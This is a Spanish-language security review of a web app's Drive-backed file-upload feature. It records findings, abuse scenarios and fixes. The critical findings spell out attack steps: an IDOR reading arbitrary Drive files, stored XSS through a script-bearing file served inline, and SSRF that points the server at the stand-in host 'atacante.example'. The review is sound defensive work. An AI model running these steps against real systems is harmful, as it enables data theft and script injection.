# Revisión de la Ola F (Gemini 4 Neon, Antigravity) — 2026-11-25

Revisión de solo lectura de origin/main..4e0bcd7. Los tres hallazgos críticos los confirmó el coordinador en el código (funciones públicas de convex/archivos/index.ts invocables desde el cliente Convex del navegador).

Revisión de solo lectura de `origin/main..HEAD` (Ola F: F1–F3 + commits `28346a4` y `4e0bcd7`).  
*Nota:* este worktree no tiene `node_modules` instalado, por lo que no se ejecutaron `tsc` ni `vitest`; los hallazgos marcados como **verificado** se confirmaron directamente en el código fuente.

---

## Hallazgos

### Crítico

#### 1. Lectura arbitraria de cualquier archivo de Google Drive (IDOR) y XSS almacenado vía mutaciones públicas `crearArchivoPendiente` + `confirmarArchivo` — **verificado**
- **Ubicación:** [`convex/archivos/index.ts:77-126`], [`convex/archivos/index.ts:162-175`], [`src/app/providers.tsx:39`], [`src/server/files.ts:238-267`]
- **Qué falla y escenario concreto:** La aplicación expone un `ConvexReactClient` autenticado con el token WorkOS del usuario en el navegador ([`providers.tsx:39`]). Como [`crearArchivoPendiente`] y [`confirmarArchivo`] son `mutation` públicas de Convex y no restringen su invocación al servidor de Next:
  1. Un participante autenticado invoca directamente `api.archivos.index.crearArchivoPendiente` con `visibilidad: 'participante'`, su propio `rondaParticipanteId`, `driveFolderId: 'x'`, `mimeType: 'application/pdf'` y `tamano: 100`, obteniendo `archivoId`.
  2. A continuación invoca `api.archivos.index.confirmarArchivo({ archivoId, driveFileId: '<ID_DE_OTRO_ARCHIVO_EN_DRIVE>', tamano: 100 })`. La mutación acepta cualquier `driveFileId` sin comprobar que provenga de Drive.
  3. Solicita `GET /api/archivos/<archivoId>`: [`puedeVerArchivo`] autoriza porque el registro pertenece a su `rondaParticipanteId`, y [`abrirDescarga`] descarga y entrega en streaming **cualquier archivo de Drive accesible por la service account u OAuth** (documentos SGC internos, ARL o certificados de otros participantes).
  4. Adicionalmente, [`crearArchivoPendiente`] no valida `mimeType` ni `tamano`. Un atacante puede subir un `.csv` con `<script>...</script>`, obtener su `driveFileId` (ver hallazgo #3), registrar otro `archivo` con `mimeType: 'text/html'` y ese `driveFileId`, y hacer que un administrador abra `/api/archivos/<id>?ver=1` (`Content-Type: text/html` + `Content-Disposition: inline`, sin `Content-Security-Policy: sandbox`), ejecutando JS en el origen de la app.
- **Corrección sugerida:** No permitir que el navegador llame directamente a las funciones internas de `archivos`. Convertir `crearArchivoPendiente`, `registrarSesionSubida`, `sesionSubida`, `avanzarSubida`, `confirmarArchivo` y `accesoArchivo` a `internalMutation`/`internalQuery` invocadas desde Next con autenticación servidor-a-servidor (p. ej. verificando tanto `ctx.auth.getUserIdentity()` como un secreto compartido solo de servidor en env `ARCHIVOS_SERVER_SECRET` con comparación en tiempo constante, o vía HTTP action interna autenticada). Además, en defensa en profundidad: validar `mimeType` contra lista blanca y `tamano > 0 && tamano <= 100 MiB` en Convex, y añadir `Content-Security-Policy: default-src 'none'; sandbox` en respuestas `inline` de [`abrirDescarga`] (permitiendo `inline` solo para PDF e imágenes).

#### 2. SSRF autenticado vía mutación pública `registrarSesionSubida` — **verificado**
- **Ubicación:** [`convex/archivos/index.ts:128-134`], [`src/server/files.ts:191`], [`src/server/google-drive.ts:255-261`]
- **Qué falla y escenario concreto:** [`registrarSesionSubida`] es una `mutation` pública y guarda `args.driveSesionUrl` sin ninguna validación de esquema ni dominio.
  1. Un participante crea un archivo pendiente (`uploadId`) y llama directamente a `api.archivos.index.registrarSesionSubida({ archivoId: uploadId, driveSesionUrl: 'https://atacante.example/hook' })` (o una IP/servicio interno).
  2. Luego envía `PUT /api/archivos/subidas/<uploadId>` con `X-Inicio-Trozo: 0`.
  3. El servidor Next lee `sesion.driveSesionUrl` y ejecuta `fetch(args.sessionUrl, { method: 'PUT', body: args.chunk })` hacia el destino elegido por el atacante. Si el servidor del atacante responde `200` con `{"id":"<victimDriveFileId>","size":"10"}`, [`subirTrozo`] confirma el archivo con ese `driveFileId` arbitrario.
- **Corrección sugerida:** Restringir [`registrarSesionSubida`] a solo servidor (como en el hallazgo #1) **y** validar tanto al guardar en Convex como en [`uploadGoogleDriveChunk`] que `sessionUrl` sea `https://www.googleapis.com/upload/drive/v3/files` (con `new URL(...)`, `protocol === 'https:'`, `hostname === 'www.googleapis.com'` y `pathname.startsWith('/upload/drive/v3/')`).

#### 3. Filtración directa de `driveSesionUrl`, `driveFileId` y `storageUrl` al cliente vía `query` públicas `sesionSubida` y `accesoArchivo` — **verificado**
- **Ubicación:** [`convex/archivos/index.ts:137-151`], [`convex/archivos/index.ts:199-215`], [`convex/archivos-pt.test.ts:34`]
- **Qué falla y escenario concreto:** Aunque los comentarios indican que `driveSesionUrl` y `driveFileId` «nunca deben salir del servidor» ([`google-drive.ts:231`], [`schema.ts:1028`]), ambas funciones son `query` públicas accesibles desde el navegador con `useConvex()`:
  - Un participante que inicia la subida de su ARL recibe `uploadId` en el navegador y consulta `api.archivos.index.sesionSubida({ archivoId: uploadId })`: obtiene la `driveSesionUrl` real de Google Drive (URL portadora que autoriza subir directamente a Drive saltándose `/api/archivos/subidas`).
  - Sobre cualquier archivo al que tenga acceso (certificado, informe publicado, F-PSEA-19, ARL), consulta `api.archivos.index.accesoArchivo({ archivoId })` y obtiene `driveFileId` (y `storageUrl` si es heredado). El propio test [`convex/archivos-pt.test.ts:34`] confirma que `userA` recibe `driveFileId`.
- **Corrección sugerida:** Aplicar el mismo cierre servidor-a-servidor del hallazgo #1 a [`sesionSubida`] y [`accesoArchivo`] para que ninguna llamada desde el navegador pueda leer `driveSesionUrl`, `driveFileId` ni `storageUrl`.

---

### Alto

#### 4. Un participante puede retirar archivos ya vinculados y enviados (ARL o evidencias de casos cerrados/en revisión) — **verificado**
- **Ubicación:** [`convex/archivos/index.ts:178-195`]
- **Qué falla y escenario concreto:** [`retirarArchivo`] es una `mutation` pública que permite retirar cualquier archivo si `archivo.subidoPor === identity.subject`, sin verificar si el archivo ya está `activo` o vinculado (`entidadId != null`).
  1. Un participante sube su documento a un caso PT y lo envía a revisión (o el caso ya está `cerrado`), o envía su ficha de registro (`estado: 'enviado'`) con PDF de ARL.
  2. Invoca `api.archivos.index.retirarArchivo({ archivoId })`. El archivo pasa a `estado: 'retirado'`.
  3. A partir de ahí [`puedeVerArchivo`] devuelve `false` incluso para administradores, rompiendo la descarga del equipo y la generación de `expediente.zip`.
- **Corrección sugerida:** Además de restringir `retirarArchivo` al flujo de servidor, para usuarios no gestores (`!isViewerIdentity(identity)`) permitir retirar **únicamente** registros en `estado === 'pendiente'` (y sin `entidadId`), nunca archivos ya confirmados/vinculados.

#### 5. Un participante puede seguir descargando un documento SGC definitivo después de retirado, reemplazado o marcado `no_aplica` — **verificado**
- **Ubicación:** [`convex/archivos/index.ts:28-32`] frente a [`src/server/sgc/drive-visibility.ts:48-53`] y [`convex/sgc/drive.ts:696-734`]
- **Qué falla y escenario concreto:** [`retirarDriveRecursoConfig`] y [`actualizarEstadoDriveRecursoConfig`] cambian `recurso.estado` a `'retirado'`/`'reemplazado'`/`'no_aplica'` manteniendo `publicaParticipante: true`. La UI oculta el recurso gracias a [`esRecursoVisibleParaParticipante`], pero [`publicadoPorEntidad.sgcDriveRecursos`] no comprueba `recurso.estado` (ni `recurso.tipo !== 'carpeta'`).
  - *Escenario:* un participante descarga `I-PSEA-02` (`/api/archivos/<id>`); luego el coordinador retira el recurso por error en el documento. El participante vuelve a abrir `/api/archivos/<id>` y obtiene `200 OK` con el documento retirado.
- **Corrección sugerida:** Reutilizar [`esRecursoVisibleParaParticipante`] dentro de `publicadoPorEntidad.sgcDriveRecursos` (verificando además `definitivo.archivoId === archivo._id`).

#### 6. Vías activas que todavía permiten guardar archivos nuevos en Convex Storage (incumple regla del usuario) — **verificado**
- **Ubicaciones:**
  1. [`convex/pt/certificate_generation.ts:35-42`]: si el deployment de Convex no tiene configuradas las variables `GOOGLE_DRIVE_*`, hace fallback silencioso a `ctx.storage.store(...)`. En producción, cualquier olvido de env en Convex escribirá todos los certificados nuevos en Convex Storage sin aviso.
  2. **4 mutaciones públicas `generateUploadUrl` aún expuestas en Convex** (y 3 wrappers en `src/server/`):
     - [`convex/fichas/index.ts:186-191`] (`api.fichas.index.generateFichaUploadUrl`, abierta a cualquier usuario autenticado) y [`src/server/rondas/fichas.ts:424-425`];
     - [`convex/pt/cases.ts:270-277`] (`api.pt.cases.generateUploadUrl`) y [`src/server/rondas/casos.ts:22-24`];
     - [`convex/pt/scores.ts:76-78`] (`api.pt.scores.generateUploadUrl`);
     - [`convex/sgc/panel.ts:67-73`] / [`convex/sgc/index.ts:43`] (`api.sgc.index.generateUploadUrl`) y [`src/server/sgc/panel.ts:229-232`].
  3. [`convex/agent/sgcMutations.ts:247-290`] y [`src/server/agent-router/index.ts:103`]: la API de agentes `POST /agent/v1/rondas/:id/sgc/evidencias/version` sigue exigiendo exclusivamente `storageId: v.id('_storage')` (y su contraparte de lectura [`convex/agent/sgc.ts:122`] devuelve `null` para evidencias en Drive).
  4. [`src/server/sgc/documentos.ts:99-113`] (`registrarDocumentoSgcVersion`) sigue aceptando únicamente `storageId` y no `archivoId`, y las mutaciones de dominio en Convex todavía aceptan `storageId` para altas nuevas (`scores.ts`, `cases.ts`, `fichas/index.ts`, `sgc/{actaInicio,drive,evidencias,instrumentosRonda,maestro,documentos}.ts`).
- **Escenario concreto:** Cualquier usuario autenticado puede obtener una URL firmada de subida llamando a `api.fichas.index.generateFichaUploadUrl`, subir un binario a Convex Storage y adjuntarlo con `replaceAcompanantes`; igualmente, si no se configuran `GOOGLE_DRIVE_*` en Convex prod, cada publicación de resultados PT genera PDFs nuevos en `_storage`.
- **Corrección sugerida:** (a) Configurar `GOOGLE_DRIVE_*` en Convex prod antes de desplegar y eliminar el fallback a `ctx.storage.store` en [`certificate_generation.ts:39-42`] (fallar explícitamente como `estado: 'fallido'` si Drive no está configurado); (b) eliminar o deshabilitar las 4 mutaciones `generateUploadUrl` y sus 3 wrappers en `src/server/`; (c) migrar o desactivar temporalmente `POST /agent/v1/rondas/:id/sgc/evidencias/version` y actualizar `src/server/sgc/documentos.ts` para `archivoId`.

#### 7. Regresión en documentos oficiales SGC: rol `consulta` recibe 404 en documentos públicos y se rechazan `.md`/`.txt` — **verificado**
- **Ubicación:** [`src/app/(protected)/dashboard/sgc/documentos/actions.ts:116-121`]/dashboard/sgc/documentos/actions.ts#L116-L121), [`convex/archivos/index.ts:56-62`], [`convex/archivos/migracion.ts:50-53`], [`convex/sgc/shared.ts:28-37,154-175`]
- **Qué falla y escenario concreto:**
  1. Un usuario con rol `consulta` tiene permiso en [`getDocumentoSgcDownloadUrlConfig`] para descargar versiones de `documentosSgc` con `visibilidad === 'publica'`, y el handler [`download/route.ts:20`]/dashboard/sgc/documentos/[id]/versiones/[versionId]/download/route.ts#L20) lo redirige a `/api/archivos/<archivoId>`. Sin embargo, [`registrarVersionOficialAction`]/dashboard/sgc/documentos/actions.ts#L120) y [`migracion.ts:52`] crean el archivo con `visibilidad: 'interna'`, y [`puedeVerArchivo`] solo permite `isViewerIdentity` (admin/staff, no `consulta`) y no tiene resolver en `publicadoPorEntidad` para `documentoSgcVersiones` (ni `rondaId`, ya que es transversal). Resultado: el usuario `consulta` obtiene `404 Archivo no encontrado`.
  2. [`DOCUMENTO_SGC_CONTENT_TYPES`] admite `text/markdown` y `text/plain`, pero [`registrarVersionOficialAction`]/dashboard/sgc/documentos/actions.ts#L116-L121) no pasa `tiposPermitidos`, por lo que `iniciarSubida` usa `TIPOS_PERMITIDOS_POR_DEFECTO` y rechaza archivos `.md`/`.txt` con `415`.
- **Corrección sugerida:** Añadir soporte en [`puedeVerArchivo`] para `documentoSgcVersiones` (permitiendo rol `consulta` cuando el `documentosSgc` asociado tiene `visibilidad === 'publica'`), y pasar `tiposPermitidos: DOCUMENTO_SGC_CONTENT_TYPES` en `registrarVersionOficialAction`.

#### 8. `uploadCaseDocumentAction` crea carpetas y sube archivos a Drive antes de validar pertenencia y estado del caso — **verificado**
- **Ubicación:** [`src/app/(protected)/ronda/[codigo]/casos/actions.ts:28-40`]/ronda/[codigo]/casos/actions.ts#L28-L40)
- **Qué falla y escenario concreto:** La server action valida solo que el usuario pertenezca a la ronda y sube inmediatamente el archivo a `ruta: ['Rondas', ronda.codigo, 'Casos', casoId]` sin comprobar primero si `casoId` existe, pertenece a ese participante o está editable. Si un participante envía un `casoId` ajeno, cerrado o inventado (p. ej. `casoId = "carpeta-basura"`), se crea la carpeta en Drive y se confirma un archivo `activo` en Drive y Convex; solo después falla `addPtCaseDocument` sin retirar el archivo creado.
- **Corrección sugerida:** Consultar el caso (verificando pertenencia del participante y que `estado` sea editable) **antes** de llamar a `subirArchivoServidor`, usar `caso.codigo` (no el `casoId` sin validar) como nombre de carpeta, y en caso de error al registrar la versión llamar a `retirar(archivoId)`.

---

### Medio

#### 9. Bucle infinito potencial en subidas por trozos ante respuesta `308` sin avance, y fallo con archivos heredados de 0 bytes en fase 2 — **verificado**
- **Ubicación:** [`src/server/files.ts:290-296,333-342`], [`src/server/google-drive.ts:262-265`], [`src/lib/subir-archivo.ts:62-68`]
- **Qué falla y escenario concreto:**
  1. Si Google Drive responde `308` sin cabecera `Range` (o con `received <= inicio`), [`uploadGoogleDriveChunk`] devuelve `{ complete: false, received: 0 }`. En [`subirArchivoServidor`] y [`subirBytesADrive`] el bucle `for (;;)` reintenta indefinidamente desde `0` hasta agotar el timeout de la función; en el navegador ([`subir-archivo.ts:66-67`]), `fallos = 0` reinicia el contador de reintentos y también entra en bucle infinito.
  2. En [`copiarHeredadosADrive`], si un archivo heredado en `_storage` tiene `tamano === 0`, [`subirBytesADrive`] envía `Content-Range: bytes 0--1/0` (inválido en Drive).
- **Corrección sugerida:** Exigir avance estricto (`recibidos > inicio` y `recibidos < total` cuando `!complete`) y un límite de iteraciones tanto en cliente como en servidor; rechazar explícitamente archivos de 0 bytes en `copiarHeredadosADrive` o usar subida simple para `0` bytes.

#### 10. Falta de idempotencia al reintentar el último trozo y mal manejo de sesión resumable caducada (404/410) — **verificado**
- **Ubicación:** [`src/server/files.ts:174-203`], [`src/server/google-drive.ts:266-268`], [`src/lib/subir-archivo.ts:57-61`]
- **Qué falla y escenario concreto:**
  1. Si el servidor confirma el último trozo en Drive y Convex (`estado: 'activo'`), pero se corta la conexión antes de que el navegador reciba el `200`, el cliente reintenta ese último trozo. [`sesionSubida`] devuelve `null` (ya no está `pendiente`) y [`subirTrozo`] responde `404 'La subida no existe o ya terminó.'`, marcando error en la UI aunque el archivo quedó subido en Drive (huérfano y sin vincular).
  2. Si la sesión resumable de Drive caduca (`404`/`410`), [`uploadGoogleDriveChunk`] lanza un `Error` genérico sin código HTTP y [`subirTrozo`] responde siempre `502`, provocando 3 reintentos inútiles desde el cliente contra una sesión muerta.
- **Corrección sugerida:** (a) Si el registro ya está `activo` y pertenece a `subidoPor` (y el `inicio` corresponde al último rango), devolver `{ completo: true, archivoId, url }`; (b) propagar el código HTTP de Drive en `uploadGoogleDriveChunk` y traducir `404`/`410` a `410 'La sesión de subida caducó. Seleccione el archivo de nuevo.'` (sin reintentar) retirando el pendiente.

#### 11. `PUT /api/archivos/subidas/[uploadId]` acepta cabecera `X-Inicio-Trozo` ausente como `0` y no limita el cuerpo si falta `Content-Length` — **verificado**
- **Ubicación:** [`src/app/api/archivos/subidas/[uploadId]/route.ts:12-16`]
- **Qué falla y escenario concreto:**
  1. `Number(request.headers.get('x-inicio-trozo'))`: en JavaScript `Number(null) === 0` y `Number('') === 0`. Una petición `PUT` sin cabecera `X-Inicio-Trozo` pasa `!Number.isInteger(inicio) || inicio < 0` y se procesa como `inicio = 0` en lugar de responder `400 'Falta el inicio del trozo.'`.
  2. Si la petición usa `Transfer-Encoding: chunked` sin `Content-Length` (o `Content-Length` no numérico), `declarado > TAMANO_TROZO` es `false` y `await request.arrayBuffer()` lee todo el cuerpo en memoria antes de comprobar el tamaño en `subirTrozo`.
- **Corrección sugerida:** Comprobar `const rawInicio = request.headers.get('x-inicio-trozo'); if (rawInicio === null || !/^\d+$/.test(rawInicio.trim())) throw new ArchivoError(400, ...)` y leer el stream cortando si supera `TAMANO_TROZO` (o exigir `Content-Length` válido).

#### 12. Carrera al crear carpetas en Drive (crítica al emitir certificados en lote) y búsqueda defectuosa en `driveNode.ts` — **verificado**
- **Ubicación:** [`convex/pt/scores.ts:166`], [`convex/_lib/driveNode.ts:60-80`], [`src/server/files.ts:98-115`]
- **Qué falla y escenario concreto:**
  1. Al publicar resultados PT, [`prepareCertificates`] programa `ctx.scheduler.runAfter(0, internal.pt.certificate_generation.generate, ...)` simultáneamente para todos los participantes. Cada acción ejecuta [`subirArchivoDrive`], que busca y crea `Archivos de la aplicación / Rondas / <código> / Certificados` en paralelo: con 15 participantes en una ronda nueva, Drive permite carpetas homónimas y crea hasta 15 carpetas `Certificados` (y `<código>`) duplicadas con los PDFs repartidos entre ellas. En Next ([`carpetaArchivos`]) tampoco hay coalescencia de promesas en vuelo (`in-flight`) ni invalidación si una carpeta cacheada se borra.
  2. En [`convex/_lib/driveNode.ts:63-66`], si la búsqueda `GET /files` falla (p. ej. 429/500), no se verifica `busqueda.ok`: `encontrada` resulta `undefined` y se intenta crear una carpeta duplicada en `POST /files`. Además, omite `corpora=drive&driveId=<GOOGLE_DRIVE_SHARED_DRIVE_ID>` (que sí usa [`google-drive.ts:212-215`]) y no sanea segmentos de ruta (`/`).
- **Corrección sugerida:** (a) Crear la carpeta `Certificados` una sola vez antes del lote (o escalonar / guardar `certificadosFolderId` en la ronda o en una tabla de carpetas indexada por ruta); (b) en `driveNode.ts`, lanzar error si `!busqueda.ok`, añadir soporte de `GOOGLE_DRIVE_SHARED_DRIVE_ID` y sanear segmentos igual que `nombreCarpetaSeguro`; (c) en `files.ts`, deduplicar promesas en vuelo por clave de carpeta.

#### 13. Migración `_storage`: `dryRun` nunca informa `sinBinario`, y la fase 2 puede atascarse en errores permanentes — **verificado**
- **Ubicación:** [`convex/archivos/migracion.ts:154-157,172-179`], [`convex/archivos/index.ts:222-239`], [`src/server/files.ts:349-372`]
- **Qué falla y escenario concreto:**
  1. En [`migrarLote`], `if (args.dryRun) continue` se ejecuta **antes** de consultar `ctx.db.system.get(storageId)` dentro de `crearArchivoHeredado`. Aunque el flujo recomendado en `F3.md` indica revisar `plan`/`sinBinario` en `dryRun`, en modo seco `sinBinario` siempre sale vacío `[]`, ocultando binarios faltantes hasta la ejecución real.
  2. En la fase 2, [`heredadosPendientesDeCopia`] toma siempre los primeros `limite` registros `activo` con `proveedor === 'convex'` sin cursor ni exclusión de fallos. Si los primeros 20 archivos tienen error permanente (p. ej. tamaño 0 o descarga fallida), [`copiarHeredadosADrive`] reintentará los mismos 20 indefinidamente sin avanzar a los restantes.
- **Corrección sugerida:** Comprobar `await ctx.db.system.get(storageId)` también en `dryRun` para poblar `sinBinario` y excluirlos del `plan`; añadir paginación con `cursor` (o parámetro `omitirIds`) en `heredadosPendientesDeCopia` y `copiarHeredadosADrive`.

#### 14. Subidas por Server Action están limitadas a 1 MB por defecto en Next.js (no 4,5 MB) — **verificado**
- **Ubicación:** [`next.config.ts:1-6`], [`src/app/(protected)/ronda/[codigo]/casos/actions.ts:20-38`]/ronda/[codigo]/casos/actions.ts#L20-L38), [`src/server/rondas/resultados.ts:31-42`], [`src/app/(protected)/dashboard/rondas/[id]/sgc/_acciones/evidencias.ts:26-32`]/dashboard/rondas/[id]/sgc/_acciones/evidencias.ts#L26-L32), [`src/app/(protected)/dashboard/rondas/[id]/sgc/_acciones/drive.ts:128-133`]/dashboard/rondas/[id]/sgc/_acciones/drive.ts#L128-L133), [`src/app/(protected)/dashboard/sgc/documentos/actions.ts:116-121`]/dashboard/sgc/documentos/actions.ts#L116-L121)
- **Qué falla y escenario concreto:** Aunque `F2.md`/`F3.md` mencionan el límite de 4,5 MB de Vercel, [`next.config.ts`] no configura `experimental.serverActions.bodySizeLimit`, cuyo valor por defecto en Next.js es **1 MB**. Un participante que sube un PDF de 2 MB en un caso PT (límite anunciado: 15 MB) o un coordinador que sube un informe general PT de 3 MB (límite anunciado: 20 MB) fallará antes de ejecutar la acción. *(Nota: el límite de 1 MB ya existía antes de la Ola F en esos formularios, pero contradice el objetivo de subir archivos grandes vía Drive).*
- **Corrección sugerida:** Migrar estos 5 formularios a `<SubidaArchivo>` (subida por trozos de 4 MiB a `/api/archivos/subidas/[uploadId]`); mientras tanto, configurar `experimental: { serverActions: { bodySizeLimit: '4mb' } }` en `next.config.ts` si se desea aprovechar el margen de Vercel.

#### 15. `authkitProxy` intercepta `/api/archivos/*` y puede redirigir a `/login` en vez de responder `401` JSON — **posible**
- **Ubicación:** [`src/proxy.ts:3-17`], [`src/server/files.ts:78-80`]
- **Qué falla y escenario concreto:** [`files.ts:78`] usa `withAuth()` sin `ensureSignedIn` expresamente para responder `401` en route handlers en lugar de redirigir. Sin embargo, [`src/proxy.ts`] tiene `middlewareAuth.enabled: true` y `/api/archivos/:path*` no está en `unauthenticatedPaths`. Si caduca la sesión WorkOS durante una subida por trozos (`PUT /api/archivos/subidas/<id>`), el proxy redirigirá a `/login` (`307`/`302`) en vez de llegar al handler y responder `401 { error: "Inicie sesión para continuar." }`, provocando un error genérico o `405` en el cliente `fetch`. *(Marcado «posible» porque no se ejecutó Next en vivo para verificar cómo `authkitProxy` responde a `PUT` sin sesión).*
- **Corrección sugerida:** Incluir `/api/archivos/:path*` en `unauthenticatedPaths` de `src/proxy.ts` (la autenticación y el `401` JSON ya los exige `withAuth()` dentro de [`files.ts:79-80`]).

---

### Bajo

#### 16. Validación inconsistente de `metadata.contentType` y `metadata.size` al vincular archivos en varios dominios — **verificado**
- **Ubicación:** [`convex/pt/cases.ts:255-260`], [`convex/pt/scores.ts:137-140`], [`convex/fichas/index.ts:310-325`], [`convex/sgc/evidencias.ts:102-105`], [`convex/sgc/maestro.ts:378-379`]
- **Qué falla y escenario concreto:** A diferencia de `actaInicio.ts`, en `addDocumentVersion` (`cases.ts`), `registrarInformeGeneral` (`scores.ts`) y `validarArchivosArl` (`fichas/index.ts`) no se valida `metadata.contentType` (en `fichas` tampoco `archivo.tamano`), y en `evidencias.ts`/`maestro.ts` no se llama a `metadatosArchivo` para contrastar tamaño y tipo reales del almacén frente a los argumentos enviados. Por ejemplo, un participante puede registrar en un caso un archivo cuyo `mimeType` real no sea el declarado en `args.contentType`.
- **Corrección sugerida:** Validar `metadata = await metadatosArchivo(ctx, args)` comparando `metadata.contentType` y `metadata.size` en todos estos dominios (y en `validarArchivosArl`, exigir `archivo.mimeType === 'application/pdf'` y `archivo.tamano <= 10 * 1024 * 1024`).

#### 17. Accesibilidad y manejo de estado en `SubidaArchivo` — **verificado**
- **Ubicación:** [`src/components/ui/SubidaArchivo.tsx:41-56,72-91`], [`src/app/(protected)/ronda/[codigo]/registro/FormularioRegistro.tsx:351-352`]/ronda/[codigo]/registro/FormularioRegistro.tsx#L351-L352), [`src/app/(protected)/dashboard/rondas/[id]/participantes/[pid]/ficha/FichaAdminEditor.tsx:307-308`]/dashboard/rondas/[id]/participantes/[pid]/ficha/FichaAdminEditor.tsx#L307-L308), [`src/app/(protected)/dashboard/rondas/[id]/sgc/f-psea-21/InstrumentosEditor.tsx:93`]/dashboard/rondas/[id]/sgc/f-psea-21/InstrumentosEditor.tsx#L93)
- **Qué falla y escenario concreto:**
  1. **Pérdida de foco al cancelar (`SubidaArchivo.tsx:86-90`):** Al pulsar «Cancelar» con teclado, el botón se desmonta y el foco cae al `<body>` en lugar de regresar al selector de archivo (`inputRef.current?.focus()`).
  2. **Input sin limpiar ante exceso de tamaño (`SubidaArchivo.tsx:41-44`):** El `return` temprano se ejecuta fuera del `try/finally`, así que `inputRef.current.value = ''` no corre; si el usuario comprime el mismo archivo y lo vuelve a seleccionar con el mismo nombre, `onChange` no se dispara.
  3. **WCAG 2.5.3 (*Label in Name*):** Cuando los consumidores pasan `etiqueta="Elegir PDF"` junto a `ariaLabel="PDF de seguridad social y ARL del acompañante 1"`, el nombre accesible (`aria-label`) no contiene el texto visible («Elegir PDF»), dificultando activación por voz.
  4. **Archivo huérfano si falla `onSubido` (`SubidaArchivo.tsx:53-56`):** Si la subida a Drive termina y luego falla el registro de dominio en `onSubido` (p. ej. `registrarPdfFirmadoF19Action`), el archivo queda `activo` y huérfano en Drive y Convex.
- **Corrección sugerida:** Devolver foco a `inputRef.current` al cancelar (tras re-habilitar el input); limpiar `inputRef.current.value = ''` también en el rechazo por `tamanoMaximo`; incluir la etiqueta visible al inicio del `ariaLabel` (p. ej. `"Elegir PDF de seguridad social y ARL del acompañante 1"`).

---

## Aspectos verificados conformes

- **Esquema y compatibilidad con producción ([`convex/schema.ts`]):** **verificado** — todos los cambios son aditivos o relajantes (campos opcionales `...ArchivoId`, nueva variante en `sgcDriveRecursos.definitivo`, 4 `storageId` relajados a opcionales, tabla nueva `archivos` con 4 índices). Compatible con datos actuales y lecturas heredadas (`urlDeRef`).
- **Inyección de cabeceras en `Content-Disposition` ([`src/lib/archivos.ts:27-35`]):** **verificado** — elimina controles/CRLF/no-ASCII en `filename` ASCII y codifica RFC 5987 en `filename*`.
- **Frontera cliente/servidor:** **verificado** — tras `4e0bcd7`, ningún módulo `'use client'` importa (directa ni transitivamente) `server-only`, `@/server/files`, `@/server/google-drive`, `@/server/archivos-rutas`, ni los barriles de servidor `@/server/rondas` / `@/server/sgc` como valores.
- **Textos y área táctil de `SubidaArchivo`:** **verificado** — textos en español con tildes correctas, `min-h-[44px]` + `.btn-outline` (`min-height: 44px`), `aria-live="polite"` + `role="status"` y `role="alert"`.

---

## Veredicto

**No se puede llevar a producción tal cual.**

### Bloqueantes obligatorios antes de desplegar
1. **Cerrar los 3 hallazgos críticos (#1, #2, #3)** impidiendo llamadas directas desde el navegador a `crearArchivoPendiente`, `registrarSesionSubida`, `sesionSubida`, `avanzarSubida`, `confirmarArchivo` y `accesoArchivo` (autenticación servidor-a-servidor entre Next y Convex + validación estricta de URL de Drive, `mimeType` y `tamano` en Convex + `CSP: sandbox` en descargas `inline`).
2. **Corregir permisos de retiro y recursos SGC retirados (#4 y #5)** para que un participante no pueda invalidar archivos ya enviados ni descargar definitivos retirados.
3. **Bloquear nuevas escrituras en Convex Storage (#6):** configurar `GOOGLE_DRIVE_*` en Convex prod y quitar el fallback de `ctx.storage.store` en certificados, además de retirar las 4 mutaciones públicas `generateUploadUrl` (y decidir el manejo de la ruta de evidencias de agentes).
4. **Corregir la regresión de rol `consulta` y `.md`/`.txt` (#7)** y validar el caso antes de subir a Drive en `uploadCaseDocumentAction` (#8).

### Condiciones recomendadas en el mismo corte o inmediatamente después
- Corregir los hallazgos medios de robustez (#9–#13: bucles ante `308` sin progreso, recuperación del último trozo / `410`, cabecera `X-Inicio-Trozo` ausente, carrera de carpetas en lote de certificados y `dryRun` de `sinBinario`) y ejecutar `pnpm test` + `pnpm exec tsc --noEmit` en un checkout con `node_modules` antes de promover a producción.
